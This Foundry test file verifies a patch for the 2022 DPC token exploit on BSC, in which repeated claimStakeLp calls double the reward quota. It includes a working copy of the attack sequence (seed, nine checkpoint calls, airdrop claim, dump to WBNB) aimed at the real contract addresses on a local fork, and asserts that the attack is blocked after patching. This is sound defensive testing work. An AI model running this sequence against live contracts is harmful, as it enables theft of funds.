// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the DPC (DARK_POOL, BSC, Sep 2022) reward-quota doubling.
//
// The fix (patch/fix.diff): stakeLp() and claimStakeLp() store the value of
// getClaimQuota() in oldClaimQuota instead of adding it to oldClaimQuota.
// getClaimQuota() already returns `timeSlice + oldClaimQuota`, so the original
// `oldClaimQuota += getClaimQuota()` counted the banked balance twice and doubled it on
// every call. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/DPC.sol) compiled with the on-chain contract's exact compiler settings; it
// is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-09-DPC_exp --match-path test/DPC_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IPairMin {
    function approve(address, uint256) external;
    function balanceOf(address) external view returns (uint256);
}

interface IDPCFull {
    function approve(address, uint256) external;
    function balanceOf(address) external view returns (uint256);
    function tokenAirdrop(address, address, uint256) external;
    function stakeLp(address, address, uint256) external;
    function claimStakeLp(address, uint256) external;
    function claimDpcAirdrop(address) external;
    function getClaimQuota(address) external view returns (uint256);
    function getdpcAirdropNum(address) external view returns (uint256);
}

interface IRouterMin {
    function swapExactTokensForTokens(uint256, uint256, address[] calldata, address, uint256)
        external
        returns (uint256[] memory);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256,
        uint256,
        address[] calldata,
        address,
        uint256
    ) external;
    function addLiquidity(address, address, uint256, uint256, uint256, uint256, address, uint256)
        external
        returns (uint256, uint256, uint256);
}

IDPCFull constant DPC = IDPCFull(0xB75cA3C3e99747d0e2F6e75A9fBD17F5Ac03cebE);
IERC20Min constant WBNB = IERC20Min(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20Min constant USDT = IERC20Min(0x55d398326f99059fF775485246999027B3197955);
IPairMin constant PAIR = IPairMin(0x79cD24Ed4524373aF6e047556018b1440CF04be3);
IRouterMin constant ROUTER = IRouterMin(0x10ED43C718714eb63d5aA57B78B54704E256024E);

/// The DeFiHackLabs attack from test/DPC_exp.sol, moved into its own contract so it can
/// run against both versions. seed() = steps before the vm.warp(+24h); the test then
/// calls the checkpoint loop, the claim and the dump exactly as testExploit() does.
contract DPCUser {
    address immutable owner = msg.sender;

    function seed() external payable {
        DPC.approve(address(ROUTER), ~uint256(0));
        USDT.approve(address(DPC), ~uint256(0));
        USDT.approve(address(ROUTER), ~uint256(0));
        PAIR.approve(address(DPC), ~uint256(0));
        WBNB.approve(address(ROUTER), ~uint256(0));

        (bool ok,) = address(WBNB).call{value: msg.value}("");
        require(ok, "wrap");
        _swap(address(WBNB), address(USDT), WBNB.balanceOf(address(this)));
        _swap(address(USDT), address(DPC), USDT.balanceOf(address(this)) / 2);
        DPC.tokenAirdrop(address(this), address(DPC), 100); // 100 USDT -> 500 DPC airdrop quota
        ROUTER.addLiquidity(
            address(USDT),
            address(DPC),
            USDT.balanceOf(address(this)),
            DPC.balanceOf(address(this)),
            0,
            0,
            address(this),
            block.timestamp
        );
        DPC.stakeLp(address(this), address(DPC), PAIR.balanceOf(address(this)));
    }

    function claimStakeLp(uint256 amount) external {
        DPC.claimStakeLp(address(this), amount);
    }

    function stakeMore(uint256 amount) external {
        DPC.stakeLp(address(this), address(DPC), amount);
    }

    function claimDpcAirdrop() external {
        DPC.claimDpcAirdrop(address(this));
    }

    /// Dump all DPC -> USDT -> WBNB to the owner (the PoC's DPCToWBNB()).
    function dump() external {
        address[] memory path = new address[](3);
        path[0] = address(DPC);
        path[1] = address(USDT);
        path[2] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            DPC.balanceOf(address(this)), 0, path, owner, block.timestamp
        );
    }

    function _swap(address a, address b, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = a;
        path[1] = b;
        ROUTER.swapExactTokensForTokens(amount, 0, path, address(this), block.timestamp);
    }
}

contract DPCPatchTest is Test {
    uint256 constant SEED = 2 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xb75ca3c3e99747d0e2f6e75a9fbd17f5ac03cebe.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 21_179_209);
        vm.label(address(DPC), "DPC");
    }

    function _applyPatch() internal {
        vm.etch(address(DPC), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// testExploit(): seed, warp 24h, claimStakeLp(1) x9, claimDpcAirdrop, dump.
    /// Returns the quota after the first and after the ninth checkpoint, the DPC minted
    /// by claimDpcAirdrop and the attacker's final WBNB.
    function _attack()
        internal
        returns (uint256 quotaAfterFirst, uint256 quotaAfterNinth, uint256 minted, uint256 wbnbOut)
    {
        DPCUser user = new DPCUser();
        vm.deal(address(this), SEED);
        user.seed{value: SEED}();

        vm.warp(block.timestamp + 24 * 60 * 60);

        for (uint256 i = 0; i < 9; i++) {
            user.claimStakeLp(1);
            if (i == 0) quotaAfterFirst = DPC.getClaimQuota(address(user));
        }
        quotaAfterNinth = DPC.getClaimQuota(address(user));

        uint256 dpcBefore = DPC.balanceOf(address(user));
        user.claimDpcAirdrop();
        minted = DPC.balanceOf(address(user)) - dpcBefore;
        user.dump();
        wbnbOut = WBNB.balanceOf(address(this));

        emit log_named_decimal_uint("quota after 1st claimStakeLp", quotaAfterFirst, 18);
        emit log_named_decimal_uint("quota after 9th claimStakeLp", quotaAfterNinth, 18);
        emit log_named_decimal_uint("DPC minted by claimDpcAirdrop", minted, 18);
        emit log_named_decimal_uint("attacker WBNB at the end (from 2 BNB)", wbnbOut, 18);
    }

    /// Control: the unpatched contract doubles the quota 8 times and the attack profits.
    function test_vulnerable_quotaDoublesAndAttackerProfits() public {
        (uint256 q1, uint256 q9, uint256 minted, uint256 wbnbOut) = _attack();
        assertEq(q9, q1 << 8, "vulnerable: each extra claimStakeLp doubles the quota");
        assertEq(minted, q9, "vulnerable: the doubled quota is minted");
        assertGt(wbnbOut, 11 ether, "vulnerable: 2 BNB -> > 11 WBNB");
    }

    /// The patched contract: the same 9 calls leave the quota at the honest 24h accrual,
    /// only that is minted, and the attacker ends far below its 2 BNB seed.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 q1, uint256 q9, uint256 minted, uint256 wbnbOut) = _attack();
        assertGt(q1, 0, "the 24h slice is still banked");
        assertEq(q9, q1, "repeated checkpoints do not grow the quota");
        assertEq(minted, q1, "only the honest 24h accrual is minted");
        assertLt(minted, 2 ether, "about 1.09 DPC, not 279.77");
        assertLt(wbnbOut, SEED, "attacker must not profit");
    }

    /// The patched staking still accrues and pays rewards: a slice is banked once per
    /// checkpoint, a second day adds a second slice, stakeLp keeps the banked quota, and
    /// claimDpcAirdrop pays exactly the quota and resets it.
    function test_patched_stakingRewardsStillAccrueAndClaim() public {
        _applyPatch();
        DPCUser user = new DPCUser();
        vm.deal(address(this), SEED);
        user.seed{value: SEED}();
        assertEq(DPC.getClaimQuota(address(user)), 0, "nothing accrued at stake time");

        vm.warp(block.timestamp + 1 days);
        uint256 day1 = DPC.getClaimQuota(address(user));
        assertGt(day1, 0, "one day of LP staking accrues a quota");

        user.claimStakeLp(1e18); // unstake 1 LP: the day-1 slice is banked once
        assertEq(DPC.getClaimQuota(address(user)), day1, "checkpoint banks the slice once");
        user.claimStakeLp(1e18); // same block: nothing new
        assertEq(DPC.getClaimQuota(address(user)), day1, "second checkpoint adds nothing");

        user.stakeMore(1e18); // restake 1 LP: stakeLp keeps the banked quota
        assertEq(DPC.getClaimQuota(address(user)), day1, "stakeLp keeps the banked quota");

        vm.warp(block.timestamp + 1 days);
        uint256 day2 = DPC.getClaimQuota(address(user));
        assertGt(day2, day1, "a second day adds a second slice");
        assertLt(day2, 3 * day1, "but only one more slice, not a doubling cascade");

        uint256 airdropBefore = DPC.getdpcAirdropNum(address(user));
        uint256 dpcBefore = DPC.balanceOf(address(user));
        user.claimDpcAirdrop();
        assertEq(DPC.balanceOf(address(user)) - dpcBefore, day2, "claim pays the accrued quota");
        assertEq(DPC.getdpcAirdropNum(address(user)), airdropBefore - day2, "airdrop allowance debited");
        assertEq(DPC.getClaimQuota(address(user)), 0, "quota reset after the claim");

        emit log_named_decimal_uint("day-1 quota", day1, 18);
        emit log_named_decimal_uint("day-2 quota claimed", day2, 18);
    }
}
